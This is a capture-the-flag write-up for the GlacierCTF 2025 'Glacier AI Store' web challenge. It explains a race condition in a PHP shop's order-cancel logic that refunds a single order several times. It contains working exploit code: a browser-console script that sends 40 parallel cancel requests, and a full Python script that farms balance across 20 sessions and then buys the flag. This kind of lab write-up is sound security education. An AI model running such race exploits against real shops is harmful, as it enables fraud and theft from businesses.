# Write-up_GlacierCTF 2025 Web Glacier AI Store

## 1. Challenge Overview

You’re given a fancy “AI‑driven” web store. Instead of clicking normal links, you talk to a chatbot that automatically navigates the site for you.

Your goals:
- Figure out how the store works.
- Get access to the secret flag.

What you see as a user:
- You can register and log in.
- You get a small starting balance (1 €).
- There are several products:
  - Glacier Stone (1 €)
  - Glacier Water (10 €)
  - Glacier Aurora Jar (100 €)
  - Glacier Flag (1000 €)
- After buying something, it appears in an “Orders” table with a “Cancel Order” button.

We clearly don’t have enough money to buy the 1000 € Glacier Flag, so there must be a bug we can abuse to print money.

---

## 2. Finding Where the Flag Comes From

Looking at the source code (or guessing how a CTF web challenge usually works), we find `web/helpers/products.php`:

```php
$products = array(
  "flag" => array(
    "title" => "Glacier Flag",
    "price" => 1000,
    "desc" => "This flag brings you joy in your life. All your work and effort putting into earning money will be worth getting this beautiful flag.",
    "ordered_desc" => file_get_contents("/flag.txt"),
    "img" => "/assets/img/glacierflag.png"
  )
);
```

Key points:
- The “Glacier Flag” product costs **1000 €**.
- Its `ordered_desc` field is `file_get_contents("/flag.txt")`.
- That means: once we **successfully buy** the `flag` product, its order description will literally contain the content of `/flag.txt`, i.e., the *real* flag.

The orders page is in `web/nav/frames/products.php` and shows:

```php
<td><?= $products[$product["product"]]["ordered_desc"]; ?></td>
```

So the plan is simple:
- Somehow get 1000 € balance.
- Buy the `Glacier Flag` product.
- Open the orders view and read the “Order Description” for the flag product.

---

## 3. Understanding the Purchase & Cancel Logic

The main logic is in `web/nav/pages/products.php`.

### 3.1 Cancel Order Branch (the juicy part)

```php
$sell = $_POST["sell"];
$reason = $_POST["reason"];
if (isset($sell) && array_key_exists($sell, $products)) {
  respondText($USER, "Cancel Order for product " . $products[$sell]["title"]);
  respondText($SYSTEM, "Cancelling Order for product " . $products[$sell]["title"]);

  $loginID = getLoginID();
  if (!hasUserProduct($loginID, $sell)) goto product_list;
  increaseBalance($loginID, $products[$sell]["price"]);
  if (isset($reason) && strlen($reason) > 0)
    respondText($USER, $reason);
  sellProduct($loginID, $sell, $reason);
  goto product_list;
}
```

What this does:
1. Check if the product you want to cancel exists (`array_key_exists`).
2. For the logged‑in user, check if they have at least one such product: `hasUserProduct($loginID, $sell)`.
3. If yes:
   - Call `increaseBalance(...)` → refund the product price.
   - Then call `sellProduct(...)` → delete one row for that product in the `user_products` table.

### 3.2 Buying a Product

Confirming a purchase:

```php
$product = $_SESSION["product"];
$btn = $_POST["btn"];
if (isset($product) && isset($btn) && array_key_exists($product, $products)) {
  unset($_SESSION["product"]);
  if ($btn === "yes") {
    $loginID = getLoginID();
    if (decreaseBalance($loginID, $products[$product]["price"])) {
      respondText($USER, $btn);
      buyProduct($loginID, $product);
      respondText($SYSTEM, "Great, we have received your order.");
    } else {
      respondText($SYSTEM, "Oh snap, seems like you don't have enough balance...");
    }
  }
  goto product_list;
}
```

To buy:
- It first tries to subtract the price (`decreaseBalance`).
- Only if that succeeds, it inserts a row with `buyProduct`.

So there is proper balance checking for buys, but the **cancel** logic is more suspicious.

---

## 4. The Vulnerability: Race Condition = Money Printer

Look again at the cancel order logic:

```php
if (!hasUserProduct($loginID, $sell)) goto product_list;
increaseBalance($loginID, $products[$sell]["price"]);
sellProduct($loginID, $sell, $reason);
```

Important details:
- `hasUserProduct($loginID, $sell)` returns **true if there is at least one row** for that user and product in the `user_products` table.
- `increaseBalance` simply does: `balance = balance + price`.
- `sellProduct` deletes **one** row matching that product via `LIMIT 1`.

In a single normal request:
- If you own **one** stone:
  - `hasUserProduct` → true
  - `increaseBalance(+1)` → balance increases by 1
  - `sellProduct` removes one stone order
  - Ending state: you have no stone, and your balance is back to where it started.

But in **many parallel requests** (a race condition):
- Suppose we send 40 cancel requests for the same product *at the same time*.
- Each request:
  1. Executes `hasUserProduct` while the row still exists.
  2. Sees that the product is owned → true.
  3. Calls `increaseBalance` → adds the price to balance.
  4. Finally, `sellProduct` removes a row.
- Only a few requests are needed to delete the single row, but **all of them might have already called `increaseBalance`**.

Result:
- You get multiple refunds for a single order.
- That’s a **money printer**.

This is a classic “check‑then‑act” race without any locking or transactions.

---

## 5. Manual Exploit via Browser (No Code Needed)

This is a nice way for beginners to understand the bug.

### 5.1 Steps in the UI

1. Use the AI/chat to go to the account page and register.
2. Log in.
3. Let the AI navigate you to the store page:
   - Confirm you see `Current Balance: 1 €`.
4. Buy **one Glacier Stone** (price = 1€):
   - Click “Order Product” on “Glacier Stone”.
   - Confirm in the chat (“Yes”).
   - Now your balance should be 0€ and you have one stone order in the table.

### 5.2 Use DevTools to Send Many Cancels

1. Open the browser dev tools console (`F12` → *Console* tab).
2. Paste this JavaScript:

```javascript
const base = window.location.origin;
const url = base + '/nav/index.php?p=145';

const formBody = new URLSearchParams();
formBody.append('sell', 'stone');
formBody.append('reason', 'please cancel my order');

const count = 40; // number of parallel cancel requests

Promise.all(
  Array.from({ length: count }, () =>
    fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
      },
      body: formBody.toString(),
      credentials: 'include', // use current logged-in session
    })
  )
).then(() => console.log('Done sending cancel requests'));
```

3. Wait for `"Done sending cancel requests"` in the console.
4. Refresh the store/orders page and look at your balance:
   - It should now be **higher than before**, even though you only ever bought and canceled a single stone.

5. Repeat:
   - If needed, buy another stone (if you don’t have one in your orders).
   - Run the script again.
   - Your balance keeps increasing.

Once you have enough balance, you can:
- Either keep using stone,
- Or switch to a more expensive product (e.g. `jar`, price = 100), so each successful race gives you bigger jumps.

Eventually, you reach 1000 €.

### 5.3 Buying the Flag

When your balance ≥ 1000€:
1. Use the store UI to buy the “Glacier Flag”.
2. Go back to the orders table.
3. Find the entry where the product is “Glacier Flag”.
4. The “Order Description” field is the **flag** (content of `/flag.txt`).

---

## 6. Simple Python Exploit Script

Below is a **simple Python script** using `requests` that:
- Registers a new user.
- Logs in.
- Repeatedly:
  - Buys a cheap product (`stone`).
  - Sends multiple parallel cancel requests to exploit the race condition.
- Once the balance is high enough, it buys the `flag` product and reads the flag from the orders page.

> Note: Change `BASE` to the URL of your instance  
> (for example: `https://glacier-ai-store-mult-2.web.glacierctf.com` or whichever you’re assigned).

```python
import re
import time
import random
import string
import concurrent.futures

import requests

# CHANGE THIS to the instance you are using:
# e.g. "https://glacier-ai-store.web.glacierctf.com"
BASE = "https://glacier-ai-store-mult-2.web.glacierctf.com"

TIMEOUT = 20
SESSION_COUNT = 20     # how many parallel sessions
CANCEL_PER_WAVE = 40   # how many cancel requests per wave
TARGET_BALANCE = 1000  # we need at least this much to buy the flag


def get_balance(sess: requests.Session) -> int | None:
    try:
        r = sess.get(f"{BASE}/nav/index.php?p=253", timeout=TIMEOUT)
    except Exception:
        return None
    m = re.search(r"Current Balance:\s*([0-9]+)\s*&euro;", r.text)
    return int(m.group(1)) if m else None


def buy(sess: requests.Session, product: str) -> None:
    try:
        sess.post(f"{BASE}/nav/index.php?p=145",
                  data={"product": product},
                  timeout=TIMEOUT)
        sess.post(f"{BASE}/nav/index.php?p=145",
                  data={"btn": "yes"},
                  timeout=TIMEOUT)
    except Exception:
        pass


def cancel_wave(sessions: list[requests.Session],
                product: str,
                reason: str) -> None:
    def worker(sess: requests.Session):
        try:
            sess.post(f"{BASE}/nav/index.php?p=145",
                      data={"sell": product, "reason": reason},
                      timeout=TIMEOUT)
        except Exception:
            pass

    with concurrent.futures.ThreadPoolExecutor(
        max_workers=len(sessions)
    ) as ex:
        list(ex.map(worker, sessions))


def main():
    main_sess = requests.Session()
    main_sess.headers.update({"User-Agent": "GlacierExploitMain/1.0"})

    # Step 1: load site to get session cookie
    main_sess.get(f"{BASE}/", timeout=TIMEOUT)

    # Step 2: register + login
    uname = "user_" + "".join(
        random.choices(string.ascii_lowercase + string.digits, k=8)
    )
    pwd = "Pw_" + "".join(
        random.choices(string.ascii_letters + string.digits, k=8)
    )
    print(f"[+] Registering user: {uname}")
    main_sess.post(f"{BASE}/nav/index.php?p=252",
                   data={
                       "form": "register",
                       "username": uname,
                       "password": pwd,
                       "password_repeat": pwd,
                   },
                   timeout=TIMEOUT)

    print("[+] Logging in main session")
    main_sess.post(f"{BASE}/nav/index.php?p=252",
                   data={
                       "form": "login",
                       "username": uname,
                       "password": pwd,
                   },
                   timeout=TIMEOUT)

    bal = get_balance(main_sess)
    print(f"[+] Initial balance: {bal}")

    # Step 3: create extra sessions all logged in as same user
    sessions: list[requests.Session] = []
    for i in range(SESSION_COUNT):
        sess = requests.Session()
        sess.headers.update({"User-Agent": f"GlacierExploitSess/{i}"})
        try:
            sess.get(f"{BASE}/", timeout=TIMEOUT)
            sess.post(f"{BASE}/nav/index.php?p=252",
                      data={
                          "form": "login",
                          "username": uname,
                          "password": pwd,
                      },
                      timeout=TIMEOUT)
            sessions.append(sess)
        except Exception:
            pass

    print(f"[+] Prepared {len(sessions)} parallel sessions")

    # Step 4: farm balance by buying & cancelling "stone"
    wave = 0
    while True:
        bal = get_balance(main_sess)
        print(f"[+] Wave {wave}, balance: {bal}")
        if bal is None:
            print("[-] Failed to read balance, aborting")
            return
        if bal >= TARGET_BALANCE:
            break

        if bal < 1:
            print("[-] Not enough balance to buy stone, aborting")
            return

        print("[+] Buying one stone")
        buy(main_sess, "stone")

        print(f"[+] Launching cancel wave with {len(sessions)} sessions")
        cancel_wave(sessions, "stone", "please cancel my stone")

        wave += 1
        time.sleep(1)  # small delay to let the server catch up

    print(f"[+] Target balance reached: {bal}")

    # Step 5: buy flag product
    print("[+] Buying flag product")
    buy(main_sess, "flag")

    # Step 6: grab orders page and extract flag
    r = main_sess.get(f"{BASE}/nav/index.php?p=253", timeout=TIMEOUT)
    text = r.text

    m = re.search(r"gctf\\{[^}]+\\}", text, re.IGNORECASE)
    if not m:
        m = re.search(r"glacierctf\\{[^}]+\\}", text, re.IGNORECASE)

    if m:
        flag = m.group(0)
        print(f"[+] FLAG: {flag}")
    else:
        print("[-] Flag pattern not found in orders page")


if __name__ == "__main__":
    main()
```

Usage:
- Install Python 3 and `requests` (e.g. `pip install requests`).
- Edit the `BASE` constant to point to your assigned instance.
- Run: `python3 exploit.py`.
- Watch the log; once the script prints the flag, you’re done.

---

